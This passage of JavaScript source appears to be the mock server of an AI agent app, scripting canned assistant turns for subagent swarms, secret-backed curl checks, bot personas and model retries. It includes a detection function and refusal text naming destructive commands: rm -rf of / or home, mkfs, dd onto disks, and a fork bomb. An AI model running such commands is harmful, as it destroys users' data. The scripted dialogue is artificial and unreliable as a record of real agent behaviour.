      args: { ...(bridge ? { action: 'start' } : {}), tasks: tasks.map(({ name, prompt }, i) => ({ name, prompt, readonly: true, ...(bridge ? { model: 'openai-codex/gpt-6' } : {}), ...(SUBTASK_ROLES[i] ? { agent: SUBTASK_ROLES[i] } : {}) })), wait },
      exec: { duration: 250, run: (turn, call, rt) => {
        const resolved = bridge ? tasks.map((x) => ({ ...x, model: { provider: 'openai-codex', model: 'gpt-6' }, parent_call: call.id })) : tasks;
        return wait ? runForeground(turn, rt, resolved, profiles) : spawnBackground(rec, resolved, profiles);
      } },
    }],
  });
  if (wait && !t.subagents) return t.step({ text: `The ${n} subagents work on. I'll sum up once they are in.` });
  if (wait) {
    const agents = t.subagents;
    await t.step({
      thinking: 'All reports are back. Pull out what matters from each and propose an order of work.',
      text: subagentSummary(`${capFirst(n)} subagents are done.`, agents),
    });
    return;
  }
  await t.step({
    thinking: 'They are running. Tell the user what I started and that the reports will arrive on their own; no polling.',
    text: md`
I've started ${n} subagents in the background:

${tasks.map((x) => `- **${x.name}**`).join('\n')}

Each one works read-only in its own session and reports back here when it's done, usually within half a minute. I'll sum up once all ${n} are in; you can keep chatting in the meantime, or open one to watch it work.`,
  });
}
/** The parent's follow-up turn once every report of a background batch has arrived. */
async function scenarioSubagentSummary(t, batch) {
  const n = batch.agents.length;
  const all = batch.agents.every((a) => a.result?.ok);
  const count = n === 2 ? 'Both' : `All ${numberWord(n)}`;
  await t.step({
    thinking: `${count} reports are in. Pull out what matters from each and propose an order of work instead of repeating them.`,
    text: subagentSummary(all ? `${count} reports are in.` : `${count} subagents have reported back, but not all of them finished.`, batch.agents),
  });
}

// ─── subagent swarm: 32 small read-only checks, 4 at a time ─────────────────
const SWARM_CRATES = ['core', 'proto', 'server', 'client', 'cli', 'secure'];
const SWARM_MODULES = ['engine.rs', 'auth.rs', 'store.rs', 'sandbox.rs', 'remote.rs', 'providers.rs', 'jobs.rs', 'bots.rs', 'memory.rs',
  'skills.rs', 'tools/bash.rs', 'tools/files.rs', 'tools/web.rs', 'tools/policy.rs', 'llm/anthropic.rs', 'llm/openai_chat.rs', 'llm/responses.rs', 'llm/sse.rs'];
/** 24 targets: one per crate, one per core module (the seeded "Audit every crate"). */
const AUDIT_TARGETS = [
  ...SWARM_CRATES.map((c) => ({ name: `Audit crate: tessera-${c}`, path: `crates/${c}`, crate: c })),
  ...SWARM_MODULES.map((m) => ({ name: `Audit module: core/${m}`, path: `crates/core/src/${m}`, crate: 'core' })),
];
/** The live swarm's 32: the audit targets plus endpoints, RPCs and two UI areas. */
const SWARM_TARGETS = [
  ...AUDIT_TARGETS,
  ...['/api/health', '/api/pair', '/api/ws'].map((e) => ({ name: `Check endpoint ${e}`, path: 'crates/server/src/lib.rs', crate: 'server' })),
  ...['send', 'save_mosaics', 'cloudflare_setup'].map((m) => ({ name: `Check RPC: ${m}`, path: 'crates/core/src/engine.rs', crate: 'core' })),
  { name: 'Review UI: transcript rendering', path: 'apps/tessera/ui/src/components', crate: null },
  { name: 'Review UI: reconnect and resync', path: 'apps/tessera/ui/src/lib', crate: null },
];
const SWARM_FINDINGS = {
  clean: ['No `unwrap()` or `expect()` on untrusted input', 'Errors keep their context all the way up', 'Clippy is clean at the workspace lint level',
    'Tests cover the happy path and the main error path', 'No locks are held across an `.await`'],
  minor: [['2 `TODO`s left over from the last refactor', 'turn them into issues or finish them'],
    ['A `clone()` of a whole `Vec` where a borrow would do', 'pass a slice instead'],
    ['`#[allow(dead_code)]` hides an unused helper', 'delete the helper'],
    ['A `debug!` line logs a full request body', 'log its length instead']],
  major: [['A `std::sync::Mutex` guard is held across an `.await` (line 212)', 'take what you need and drop the guard before awaiting'],
    ['The error path of `open()` has no test', 'add a test with an unreadable file'],
    ['A 10 s timeout is hard-coded instead of read from the config', 'use `config.agent.timeout`'],
    ['An `unwrap()` on a header value a client controls (line 88)', 'return `bad_request` instead']],
};
const SWARM_PACE = { chunk: [24, 48], delay: [20, 30] };
/** One swarm task (deterministic per target): prompt, 2–4 tool steps, a 3–6 line report, verdict for the summary. */
function swarmTask(target) {
  const rnd = mulberry32(hashStr(target.name));
  const pick = (arr) => arr[Math.floor(rnd() * arr.length)];
  const roll = rnd();
  const level = roll < 0.6 ? 'clean' : roll < 0.87 ? 'minor' : 'major';
  const { path: p, crate } = target;
  const [finding, fix] = level === 'clean' ? [pick(SWARM_FINDINGS.clean), null] : pick(SWARM_FINDINGS[level]);
  const other = pick(SWARM_FINDINGS.clean.filter((f) => f !== finding));
  const file = p.endsWith('.rs') ? p : `${p}/src/lib.rs`;
  const steps = [
    { thinking: `Start with panics on untrusted input in ${p}.`, call: grepCall('unwrap\\(|expect\\(', p,
      level === 'major' && /unwrap/.test(finding) ? `${file}:88:        let v = req.headers().get("x-device").unwrap().to_str().unwrap();` : `No matches for \`unwrap\\(|expect\\(\` in ${p}`) },
    { thinking: 'Any leftover TODOs?', call: grepCall('TODO|FIXME', p,
      level === 'minor' && /TODO/.test(finding) ? `${file}:41:    // TODO: drop once every client sends attachments\n${file}:188:    // TODO: batch these writes` : `No matches for \`TODO|FIXME\` in ${p}`) },
    { thinking: 'What does the linter say?', call: crate
      ? bashCall(`cargo clippy -p tessera-${crate} -q 2>&1 | tail -n 2`, level === 'clean' ? '' : `warning: 1 warning emitted (${file})`)
      : bashCall(`npx tsc --noEmit -p apps/tessera/ui 2>&1 | tail -n 2`, '') },
    { thinking: 'Skim the top of the file for the overall shape.', call: readCall(file, numbered(`//! ${target.name.replace(/^[^:]*: /, '')}\n\nuse std::sync::Arc;\n\npub(crate) mod tests;`)) },
  ].slice(0, 2 + Math.floor(rnd() * 3));
  const verdict = level === 'clean' ? 'clean' : level === 'minor' ? '1 minor issue' : 'needs attention';
  const report = [`## ${target.name}`, `**Verdict:** ${verdict}`, `- ${finding}`, ...(level === 'major' || rnd() < 0.5 ? [`- ${other}`] : []),
    ...(fix ? [`**Fix:** ${fix}.`] : [])].join('\n');
  return {
    name: target.name, level, finding,
    prompt: `Audit ${p} (read-only). Look for panics on untrusted input, leftover TODOs, lint warnings and locks held across an await. Reply in at most 6 lines: verdict, findings with file:line, one fix.`,
    opener: `Checking ${p}.`,
    steps,
    wrap: level === 'clean' ? 'Nothing worth flagging. Short report.' : 'One thing worth fixing. Report it with the fix.',
    report,
    gist: level === 'clean' ? 'clean' : `${verdict}: ${finding.charAt(0).toLowerCase()}${finding.slice(1)}`,
    next: fix,
  };
}
/** A swarm child's turn: its 2–4 tool steps, then its report, in about `total` ms (fast streaming). */
function swarmChildScenario(task, total) {
  return async (t) => {
    const k = task.steps.length;
    const each = Math.max(250, Math.round((total - 1100 - k * 600) / k)); // ~600 ms of streaming per step
    for (const [i, s] of task.steps.entries()) {
      const exec = { ...s.call.exec, chunks: undefined, duration: Math.max(200, each + randInt(-150, 150)) };
      await t.step({ pace: SWARM_PACE, thinking: s.thinking, text: i === 0 ? task.opener : '', calls: [{ ...s.call, exec }] });
    }
    await t.step({ pace: SWARM_PACE, thinking: task.wrap, text: task.report });
  };
}
const swarmStartedText = (n) => md`
I've started ${n} subagents in the background, one per check. ${MAX_SUBAGENTS} run at a time and the rest wait for a free slot, so the whole batch takes about a minute.

Each one is read-only and reports back here in a few lines. I'll sum up once all ${n} are in; open any of them to watch it work.`;
/** The parent's wrap-up of a swarm: counts per verdict, what needs attention, one order of work. */
function swarmSummary(intro, agents) {
  const done = agents.filter((a) => a.result?.ok);
  const of = (level) => done.filter((a) => a.task.level === level);
  const [clean, minor, major] = [of('clean'), of('minor'), of('major')];
  const stopped = agents.length - done.length;
  const short = (a) => a.name.replace(/^[^:]*: /, '');
  const parts = [`${intro} **${clean.length} clean**, **${minor.length}** with a minor issue, **${major.length}** that need attention${stopped ? `, and ${stopped} that did not finish` : ''}.`];
  if (major.length) parts.push(`**Needs attention**\n${major.map((a) => `- **${short(a)}:** ${a.task.finding}; ${a.task.next}`).join('\n')}`);
  if (minor.length) parts.push(`**Minor** (${minor.map(short).join(', ')}): leftover TODOs, needless clones and noisy logs. Worth one sweep, not urgent.`);
  parts.push(`**What I'd do next:** ${major.length ? `fix the ${major.length === 1 ? 'one' : major.length} above on a branch, with a test each, then sweep the minor ones.` : minor.length ? 'sweep the minor ones in one small PR; nothing is urgent.' : 'nothing; the workspace is in good shape.'} Want me to start?`);
  return parts.join('\n\n');
}
/** "swarm|fan out|30 subagents": 32 read-only subagents in the background, 4 at a time. */
async function scenarioSwarm(t, text, rec) {
  const tasks = SWARM_TARGETS.map((target) => {
    const task = swarmTask(target);
    return { ...task, scenario: () => swarmChildScenario(task, randInt(4000, 9000)) };
  });
  const n = tasks.length;
  await t.step({
    thinking: `${n} small, independent checks. Fan them out to read-only subagents in the background; the server runs ${MAX_SUBAGENTS} at a time and queues the rest, so start them all at once and don't poll.`,
    text: `That's ${n} independent checks, so I'll fan them out to read-only subagents. ${MAX_SUBAGENTS} run at a time; the rest wait for a slot.`,
    calls: [{
      name: 'agent',
      args: { tasks: tasks.map(({ name, prompt }) => ({ name, prompt, readonly: true })), wait: false },
      exec: { duration: 250, run: () => spawnBackground(rec, tasks, [], { summary: scenarioSwarmSummary }) },
    }],
  });
  await t.step({ thinking: 'They are queued and running. Say what I started and that I will sum up at the end; no polling.', text: swarmStartedText(n) });
}
async function scenarioSwarmSummary(t, batch) {
  const n = batch.agents.length;
  const all = batch.agents.every((a) => a.result?.ok);
  await t.step({
    thinking: `All ${n} reports are in. Count the verdicts, surface only what needs attention, and propose one order of work.`,
    text: swarmSummary(all ? `All ${n} reports are in.` : `All ${n} subagents have reported back, but not all of them finished.`, batch.agents),
  });
}

const SCENARIOS = [
  [/\bfolder setup\b/i, scenarioFolderSetup],
  [/^say one word\b/i, async (t, text) => { if (/slowly/i.test(text)) await t.sleep(2500); return t.step({ text: 'Water.' }); }],
  [/^(remind me|look up .* every) /i, scenarioRemind],
  [/^ask me for (a login|a bare login|an api key)/i, scenarioLogin],
  [/^ask me (a (long )?question|yes or no|for a word|two things)/i, scenarioQuestion],
  [/\bplot the build times\b/i, scenarioBuildTimes],
  [/\bdiagram the office network\b/i, scenarioOfficeNetwork],
  [/\b(server dashboard|dashboard of my server)\b/i, scenarioDashboard],
  [/\b(VRAM|fit on my GPU)\b/i, scenarioEstimator],
  [/\bshop computers doing\b/i, scenarioHosts],
  [/\bmodel pipeline\b/i, scenarioPipeline],
  [/\b(three drives|backup timeline|broken visual|empty visual|narrow visual)\b/i, scenarioFigure],
  [/\bthink in parts\b/i, scenarioThoughts],
  [/\bwork ?log\b/i, scenarioWorklog],
  [/\btask list\b/i, scenarioTaskList],
  [/\breport as you go\b/i, scenarioReports],
  [/\b(write|make|take|jot)\s+(me\s+)?(a\s+)?notes?\b|\bnote\s+(this|that|it)\s+down\b/i, scenarioNote],
  [/\b(look at|what do you see|can you see)\b/i, scenarioLook],
  [/\b(draw|plot)\b/i, scenarioVisual],
  [/\b(sketch|illustrate)\b/i, (t, text, rec) => scenarioWhiteboard(t, text, rec, { quiet: true })],
  [/\b(whiteboard|visuali[sz]e|diagram|topology|board|sign|signature)\b/i, scenarioWhiteboard],
  [/\bstream/i, scenarioStream],
  [/\bflood/i, scenarioFlood],
  [/\b(swarm|fan[ -]?out|30 subagents)/i, scenarioSwarm],
  [/\b(subagents?|parallel|delegate|research)/i, scenarioSubagents],
  [/\bnuke\b/i, scenarioNuke],
  [/\bdemo/i, scenarioDemo],
  [/\b(error|fail)/i, scenarioError],
  [/\b(delete|approve|deploy|look through)|\brm\s/i, scenarioApproval],
  [/\b(edit|fix|refactor)/i, scenarioEdit],
  [/\b(test|run|build)/i, scenarioBash],
  [/\blong/i, scenarioLong],
];
/** The chat's model is on a model server of the user's that is switched off (`POST /__mock/provider-offline`). */
function offlineProvider(rec) {
  const ref = rec.info.model ?? state.serverInfo.default_model;
  return state.providers.find((p) => p.id === ref?.provider && p.offline) ?? null;
}
/** Like providers.rs: `llama.cpp (local) isn't answering at 192.168.1.20:8080`. */
function notAnswering(p) {
  let place = p.base_url;
  try { place = new URL(p.base_url).host; } catch { /* as it is */ }
  return `${p.name || p.id} isn't answering at ${place}`;
}
/** How long the engine waits before it asks such a model again, and how often: `&wait=ms&tries=n`. */
const retryPlan = (url) => ({ wait: Number(url.searchParams.get('wait') ?? 900), tries: Number(url.searchParams.get('tries') ?? 1) });
/** What people call the chat's model (engine.rs `model_name`). */
const modelCalled = (rec) => modelInfo(rec.info.model ?? state.serverInfo.default_model)?.name || 'The model';
/** Why the chat's model doesn't answer now (engine.rs `model_failed`): its server is switched off, or its provider takes
 *  no more requests (`POST /__mock/model-busy`). `why` is for the person, `said` is the provider's. */
function noAnswer(rec) {
  const off = offlineProvider(rec), name = modelCalled(rec);
  const prov = state.providers.find((x) => x.id === (rec.info.model ?? state.serverInfo.default_model)?.provider);
  if (state.signIns.out && prov?.kind === 'openai_codex' && !prov.authenticated) return { ended: true, why: 'Your ChatGPT sign-in ended.', said: 'HTTP 401: the ChatGPT sign-in ended (refresh_token_invalidated). Sign in again.' };
  if (off) return { now: `${name} isn't answering`, why: `${name} can't be reached. Start its server, or use another model.`, said: notAnswering(off) };
  if (state.modelBusy && (rec.info.model ?? state.serverInfo.default_model)?.model === state.modelBusy) return { now: `${name} is busy`, why: `${name} is busy.`, said: 'HTTP 529: Overloaded (overloaded_error)' };
}
/** A model that doesn't answer is asked again after a pause: its chat says so until it answers. Then the turn ends and
 *  the chat says why. */
async function scenarioNoAnswer(t, text, rec) {
  const { wait, tries } = state.retryPlan ?? { wait: 900, tries: 1 };
  for (let n = 1, no; n <= tries && (no = noAnswer(rec)) && !no.ended; n++) {
    rec.info.waiting = `${no.now}, trying again (${n} of 10)`;
    rec.info.retry_at = now() + wait;
    emitSession(rec);
    await t.pause(wait);
  }
  delete rec.info.waiting;
  delete rec.info.retry_at;
  const no = noAnswer(rec);
  if (no) throw { turnFailed: `${no.why}\n${no.said}` };
  emitSession(rec);
  await pickScenario(text, rec)(t, text, rec);
}
function pickScenario(text, rec) {
  // engine/claude_code.rs: Claude Code isn't signed in any more (`cc::SIGN_IN_ENDED`).
  if (rec.info.model?.provider === 'claude-code' && claudeCodeState === 'signed_out') return () => { throw { turnFailed: 'Your Claude sign-in ended.\nSign in again in Settings → Models, then send a message to try again.' }; };
  if (claudeSetup.guard && rec.info.model?.provider === 'claude-code') return () => { throw { turnFailed: `Could not start Claude Code (C:\\Users\\Ann\\.local\\bin\\claude.exe): ${GUARD_NEEDED}` }; };
  if (claudeSetup.guard && /downloads|try again/i.test(text)) return scenarioRefusedByWindows;
  if (noAnswer(rec)) return scenarioNoAnswer;
  if (rec.info.private) return scenarioPrivate; // web search only: no files, shell, bots or subagents
  if (rec.info.kind === 'channel') return scenarioRoom;
  if (findBotTarget(text, sessionBot(rec))) return scenarioMessageBot; // "ask @forge …" (bot chats and plain chats)
  if (secretsUsedBy(text).length) return scenarioSecret; // "check $GITHUB_PASSWORD still works"
  const run = SCENARIOS.find(([re]) => re.test(text))?.[1] ?? scenarioDefault;
  // Subagents off for this chat: the model isn't offered the `agent` tool.
  if (rec.info.subagents === false && (run === scenarioSubagents || run === scenarioSwarm)) return scenarioAlone;
  return run;
}
/** "think in parts": reasoning in several parts, some empty (hidden reasoning), streamed slowly; one block on screen. */
async function scenarioThoughts(t) {
  await t.step({
    thoughts: ['', 'First, the logs: the errors start right after the deploy.', null, '', 'Then the config: the new timeout is far too short.', null, ''],
    pace: { think: 18, text: 60 },
    text: 'The new timeout is too short; raise it back to 30 s.',
  });
}
/** Subagents are off in this chat: the work is done without delegating. */
async function scenarioAlone(t) {
  await t.step({ thinking: "Subagents are off in this chat, so I'll do it myself, step by step.", text: "I'll handle this myself here (subagents are off in this chat). Here's what I found: nothing that needs a helper." });
}

// ─── secrets used by commands (auth.rs secrets_for / mark_used) ─────────────
/** `$VAR` / `${VAR}` names in a shell command (auth.rs referenced_vars). */
function referencedVars(command) {
  const out = new Set();
  for (const m of String(command ?? '').matchAll(/\$(?:\{([A-Za-z0-9_]+)\}|([A-Za-z0-9_]+))/g)) out.add(m[1] ?? m[2]);
  return out;
}
/** The environment variables a secret provides: `$NAME`, or `$NAME_<FIELD>` with `totp` as `$NAME_OTP`. */
function secretVars(name, s) {
  if (s.kind === 'token') return [name];
  return Object.keys(s.fields).map((f) => (f === 'totp' ? `${name}_OTP` : `${name}_${f.toUpperCase()}`));
}
/** [name, secret] of every secret whose variables `command` names that this chat (`rec`, when given) may use
 * on the server: any-chat secrets, or ones for its bot; never in private chats. */
function secretsUsedBy(command, rec) {
  const refs = referencedVars(command);
  if (!refs.size) return [];
  const bot = rec?.info?.bot_id ?? null;
  const may = (s) => !rec || (!rec.info?.private && s.on_server !== false && (!s.bots || (bot && s.bots.includes(bot))));
  return [...state.secrets].filter(([name, s]) => may(s) && secretVars(name, s).some((v) => refs.has(v)));
}
/** A bash call started: remember that it used these secrets (Settings shows "last used"). */
function markSecretsUsed(command) {
  const t = now();
  for (const [, s] of secretsUsedBy(command)) s.last_used = t;
}
/** A message naming a secret's variables: call the service with them (names only, never the values). */
async function scenarioSecret(t, text) {
  const used = secretsUsedBy(text);
  const known = new Set(used.flatMap(([n, s]) => secretVars(n, s)));
  const vars = [...referencedVars(text)].filter((v) => known.has(v));
  const host = used.find(([, s]) => s.hosts.length)?.[1].hosts[0] ?? 'api.example.com';
  const pass = vars.find((v) => v.endsWith('_PASSWORD'));
  const user = pass?.replace(/_PASSWORD$/, '_USERNAME');
  const auth = [
    ...(pass ? [`-u "$${user}:$${pass}"`] : []),
    ...vars.filter((v) => v !== pass && v !== user).map((v) => (v.endsWith('_OTP') ? `-H "X-OTP: $${v}"` : `-H "Authorization: Bearer $${v}"`)),
  ].join(' ');
  const names = used.map(([n]) => `\`${n}\``).join(' and ');
  const [r] = await t.step({
    thinking: `They want me to use ${vars.map((v) => `$${v}`).join(', ')}. Secrets reach commands as environment variables and are scrubbed from output, so name the variables and never echo the values.`,
    text: `I'll check against ${host}. The command only names the variables, so the values never show up here.`,
    calls: [bashCall(`curl -s -o /dev/null -w "%{http_code}\\n" ${auth} https://${host}/`, '200')],
  });
  await t.step({
    thinking: r.denied ? 'Denied. Nothing ran, so nothing used the secret.' : 'HTTP 200: the credentials work. Say so briefly.',
    text: r.denied ? `OK, I didn't run it, so ${names} ${used.length === 1 ? 'was' : 'were'} not used.`
      : `${host} answered **200**, so ${names} ${used.length === 1 ? 'works' : 'work'}. Settings → Privacy & safety → Passwords & keys now shows ${used.length === 1 ? 'it' : 'them'} as used just now.`,
  });
}

// ─── safety: catastrophic commands ──────────────────────────────────────────
const REFUSED_TEXT = 'Refused: this command could destroy the system and is blocked in every permission mode, including YOLO.';
/** True for commands no permission mode may run: rm -r of / ~ /*, mkfs, dd onto a disk, fork bombs. */
function isCatastrophic(command) {
  const c = String(command ?? '');
  for (const raw of c.split(/&&|\|\||[;\n|]/)) {
    const seg = raw.trim().replace(/^sudo\s+/, '');
    if (/^mkfs(\.\w+)?(\s|$)/.test(seg)) return true;
    if (/^dd\s.*\bof=\/dev\/(sd|hd|vd|xvd|nvme|mmcblk|disk)/.test(seg)) return true;
    const m = seg.match(/^(?:\/(?:usr\/)?bin\/)?rm\s+(.*)$/);
    if (!m) continue;
    const args = m[1].split(/\s+/).filter(Boolean);
    const recursive = args.some((a) => /^-[a-zA-Z]*[rR]/.test(a) || a === '--recursive');
    const targets = args.filter((a) => !a.startsWith('-')).map((a) => a.replace(/^["']|["']$/g, ''));
    if (recursive && targets.some((a) => /^(\/+\*?|\/\.\*?|~\/?\*?|\$\{?HOME\}?\/?\*?)$/.test(a))) return true;
  }
  if (/>\s*\/dev\/(sd[a-z]|nvme\d|hd[a-z]|vd[a-z]|mmcblk\d)/.test(c)) return true;
  if (/:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/.test(c)) return true;
  return false;
}
const NUKE_ANSWER = md`
The harness refused it, and that's by design: \`rm -rf /\` is on the short list of **catastrophic commands** that are blocked in every permission mode, **YOLO included**. Nothing was deleted.

The list covers:

- recursive deletes of \`/\`, \`/*\` or your home directory
- formatting disks (\`mkfs\`) and raw writes to block devices (\`dd of=/dev/sd…\`)
- fork bombs

YOLO means *nothing asks*, not *anything goes*. If you want to clean something up, name it (for example \`target/\` or \`node_modules/\`) and I'll remove just that.`;

// ─── bots: personas, private messages and rooms ─────────────────────────────
const MAX_ROOM_TURNS = 8;
const TOOL_PRESETS = ['full', 'coding', 'research', 'assistant', 'read_only', 'custom'];
const RESERVED_HANDLES = new Set(['user', 'you', 'all', 'everyone', 'here', 'tessera', 'main']);
const BOT_PALETTE = ['#a48bff', '#efb15a', '#5b9dff', '#4cc38a', '#f06a8a', '#3fb8c9', '#e5795a', '#c07bf0'];
const botById = (id) => state.bots.find((b) => b.id === id);
const botByHandle = (h) => state.bots.find((b) => b.handle === String(h).toLowerCase());
/** The bot a chat or duty session talks to; null for plain chats, channels, and deleted bots. */
const sessionBot = (rec) => (rec.info.kind !== 'channel' && rec.info.bot_id ? botById(rec.info.bot_id) ?? null : null);
function normHandle(s) {
  return String(s ?? '').normalize('NFKD').replace(/[̀-ͯ]/g, '').trim().replace(/^@+/, '').toLowerCase()
    .replace(/\s+/g, '-').replace(/[^a-z0-9_-]/g, '').slice(0, 24);
}
/** DM title: "@nova ↔ @forge", or "Your chats → @forge" when a plain (non-bot) chat's agent wrote. */
const dmTitle = (sender, recipient) => (sender ? `@${sender.handle} ↔ @${recipient.handle}` : `Your chats → @${recipient.handle}`);
/** bots.rs may_hand_to: the recipient takes work from others (`askable`), and the sender's `can_message` allows
 * it, or (a plain chat) chats may hand work to bots (get_security's `bot_handoff` isn't "off"). */
const canMessage = (sender, recipient) =>
  recipient.askable !== false && (sender ? sender.can_message.includes('*') || sender.can_message.includes(recipient.handle) : settingsState().security.bot_handoff !== 'off');
/** Why a hand-off is refused, in the server's words (engine.rs message_bot). */
function handoffRefusal(sender, recipient) {
  if (recipient.askable === false) return `@${recipient.handle} takes work only from the user, not from other chats or bots (its settings). Do it here, or ask the user to talk to it.`;
  if (!sender) return 'Chats may not hand work to bots: the user turned that off (Settings → Privacy & safety). Do it here, or ask the user to talk to the bot.';
  return `${sender.name} is not allowed to message @${recipient.handle}`;
}
/** Which voice a bot answers in, from its tool preset. */
function persona(bot) {
  switch (bot?.tools) {
    case 'assistant': return 'planner';
    case 'coding': case 'full': return 'engineer';
    case 'research': case 'read_only': return 'researcher';
    default: return 'generic';
  }
}
const MENTION_RE = /(?<![\w@])@([a-z0-9_-]+)/gi;
const withoutMentions = (text) => String(text ?? '').replace(MENTION_RE, '').replace(/\s+/g, ' ').trim();
/** The user's words, trimmed for quoting back. */
const quoteOf = (text, n = 110) => truncate(stripMarkdown(withoutMentions(text)), n) || 'this';
const STOPWORDS = new Set(('the a an and or but if then so to of in on at for with about from into by is are was were be been it its this that these those ' +
  'what which who how why when where do does did can could should would will just me my you your we our they them their please any some there here ' +
  'have has had not no yes also more most other than as up out get put let make thoughts think know want need like hi hello hey').split(' '));
function keywords(text, n = 5) {
  const words = stripMarkdown(withoutMentions(text)).toLowerCase().match(/[a-z0-9][a-z0-9+#-]*/g) ?? [];
  return uniq(words.filter((w) => w.length > 2 && !STOPWORDS.has(w))).slice(0, n);
}
const isGreeting = (text) => {
  const t = withoutMentions(text);
  return /^(hi|hello|hey|yo|hiya|howdy|morning|good (morning|afternoon|evening))\b/i.test(t) && t.split(/\s+/).length <= 4;
};
function mentionsIn(text, members) {
  const out = [];
  for (const m of String(text ?? '').matchAll(MENTION_RE)) {
    const bot = members.find((b) => b.handle === m[1].toLowerCase());
    if (bot && !out.includes(bot)) out.push(bot);
  }
  return out;
}

// Fictional sources (reserved .example domains) for web_search results and Scout's answers.
const SOURCES = [
  { title: 'Rooms, not pipelines: how Hivemind runs agent teams', url: 'https://hivemind.example/blog/rooms', note: 'agents share a thread and @mention each other to hand off, with a cap on turns per message' },
  { title: 'Quorum 0.9 release notes', url: 'https://quorum.example/changelog/0.9', note: 'private agent-to-agent threads the user can audit; each agent keeps its own tools and memory' },
  { title: 'Separation of duties for LLM agents', url: 'https://papers.example/abs/2604.01123', note: 'narrow per-agent toolsets cut harmful tool calls noticeably in their evaluations' },
  { title: 'Relay docs: the supervisor pattern', url: 'https://relay.example/docs/supervisor', note: 'one coordinator talks to the user; the workers never do' },
  { title: 'Long-context local models, measured', url: 'https://bench.example/posts/long-context-2026', note: 'quality drops sharply past about 32k tokens on most 20–30B models' },
  { title: 'Designing reconnect-safe streaming APIs', url: 'https://eng.example/streaming-resync', note: 'persist first, broadcast second; clients resync by sequence number' },
  { title: 'What self-hosters want from agent tools (survey)', url: 'https://survey.example/2026/self-hosted-agents', note: 'approvals from the phone and model choice rank above raw capability' },
];
function pickSources(seed, n = 3) {
  const h = hashStr(seed);
  return Array.from({ length: Math.min(n, SOURCES.length) }, (_, i) => SOURCES[(h + i * 3) % SOURCES.length]);
}
const capFirst = (s) => s.charAt(0).toUpperCase() + s.slice(1);
function searchResultText(query, sources) {
  return `${sources.length} results for "${query}"\n\n` + sources.map((s, i) => `${i + 1}. ${s.title}\n   ${s.url}\n   ${capFirst(s.note)}.`).join('\n\n');
}
const sourceBullets = (sources) => sources.map((s) => `- [${s.title}](${s.url}): ${s.note}`).join('\n');
const webSearchCall = (query, sources) => ({ name: 'web_search', args: { query }, exec: { duration: 900, text: searchResultText(query, sources) } });
const calendarCall = (args, text) => ({ name: 'calendar', args, exec: { duration: 500, text } });
const recallCall = (query) => ({
  name: 'recall', args: { query },
  exec: {
    duration: 450,
    text: [
      `2 matches for "${query}"`,
      '- Launch planning · 1 hour ago: "Nice. Nova, put the launch checklist on my Thursday."',
      '- Plan my week · yesterday: "Launch is Thursday, and I want two focused mornings for the Android layout work."',
    ].join('\n'),
  },
});
const CHECK_OUTPUT = [
  ...['proto', 'core', 'client', 'server', 'cli'].map((c) => `    Checking tessera-${c} v0.1.0 (/home/user/projects/tessera/crates/${c})`),
  '    Finished `dev` profile [unoptimized + debuginfo] target(s) in 3.41s',
].join('\n');
const GIT_LOG_OUTPUT = [
  '9f2c1e4 store: move search to FTS5',
  '4b7a0d2 client: wait for entry_added in the reconnect test',
  'e13c9a8 server: treat lagged receivers as a resync hint',
  '7d5f2b1 ui: container queries for the app shell',
  '2a8e6c0 ci: split test and lint jobs',
].join('\n');

/** Runs a reply: one step, or a tool step (`pre` + `calls`) followed by the answer (`after` + `text`). */
async function speak(t, r, extra = {}) {
  if (!r.calls?.length) {
    await t.step({ ...extra, thinking: r.thinking, text: r.text });
    return [];
  }
  const results = await t.step({ ...extra, thinking: r.thinking, text: r.pre, calls: r.calls });
  await t.step({ ...extra, thinking: r.after, text: r.text });
  return results;
}

function briefingText() {
  return md`
Good morning! Here's your briefing.

**Calendar**
- 09:30 stand-up, 14:00 design review (foldable layout)
- Free after 14:30; tomorrow morning is held for the Android layout work
- Thursday: launch checklist at 10:00, launch at 16:00

**Inbox:** one thing is urgent: the domain renewal notice expires in 5 days. Two invoices can wait until Friday.

**Build:** Forge says main is green (21 of 21 tests passing).

**News you follow**
- A new llama.cpp release speeds up prompt processing on long contexts
- The reconnect-safe streaming write-up you bookmarked has a follow-up on resync strategies

Have a lovely day! Shall I draft a reply to the renewal notice?`;
}
function digestText(sources) {
  return md`
## This week's digest

${sources.map((s, i) => `${i + 1}. [${s.title}](${s.url}): ${s.note}`).join('\n')}

Most relevant for Tessera: the first two, since both describe patterns we ship. Confidence: high on the release notes, medium on the benchmarks.`;
}

/** A bot's answer in its own chat or duty run (the default scenario), in its voice. */
function botChatReply(bot, text) {
  const q = quoteOf(text);
  const kw = keywords(text);
  const greet = isGreeting(text);
  switch (persona(bot)) {
    case 'planner': {
      if (greet) return {
        thinking: 'A hello. Keep it warm and short: the one thing that matters this week, then offer help.',
        text: md`
Hi! Lovely to hear from you. Here's where things stand:

- **Today:** stand-up at 09:30 and a design review at 14:00; the rest of the afternoon is free
- **This week:** the launch is on Thursday, and the checklist is already on your calendar

Want a proper rundown of today, or is there something I can take off your plate?`,
      };
      const briefing = /\bbrief/i.test(text);
      if (briefing || /\b(today|calendar|week|schedule|plan|remind|agenda|morning|tomorrow|meeting)/i.test(text)) return {
        thinking: `They asked: "${truncate(q, 90)}". Check the calendar before suggesting anything, so nothing gets double-booked.`,
        pre: briefing ? 'Pulling today together.' : 'Let me check your calendar first.',
        calls: [calendarCall({ action: 'list', range: /\bweek\b/i.test(text) ? 'this week' : 'today' }, CAL_TODAY)],
        after: 'Two meetings today, a free afternoon, launch on Thursday. Lead with the plan, flag the one risk, offer a next step.',
        text: briefing ? briefingText() : md`
Here's what I'd suggest for *"${q}"*:

1. **08:45–09:15:** inbox and anything urgent, so it doesn't follow you around
2. **10:00–12:00:** the real work, meeting-free (I'll hold the time)
3. **14:00:** design review (30 minutes)
4. **15:00 onwards:** launch prep, with Forge's build status in hand

One thing to watch: Thursday is launch day, so I'd keep tomorrow afternoon light. Shall I block it off?`,
      };
      return {
        thinking: `"${truncate(q, 90)}". Say what I'll do, when, and who else is needed. Short, and offer to set it up.`,
        text: md`
Of course! Here's how I'd handle *"${q}"*:

- **First:** I'll note it with a due date before Thursday's launch, so it doesn't slip
- **Then:** a reminder tomorrow at 09:00, and it goes into your morning briefing
- **If it needs Forge or Scout,** I'll ask them directly and report back

Want me to go ahead and set that up?`,
      };
    }
    case 'engineer': {
      if (greet) return {
        thinking: 'Greeting. Give status, ask for the task.',
        text: md`
Hey. Tree's clean:

~~~sh
$ git status --short
$ cargo check --workspace
    Finished \`dev\` profile [unoptimized + debuginfo] target(s) in 3.41s
~~~

What are we fixing?`,
      };
      return {
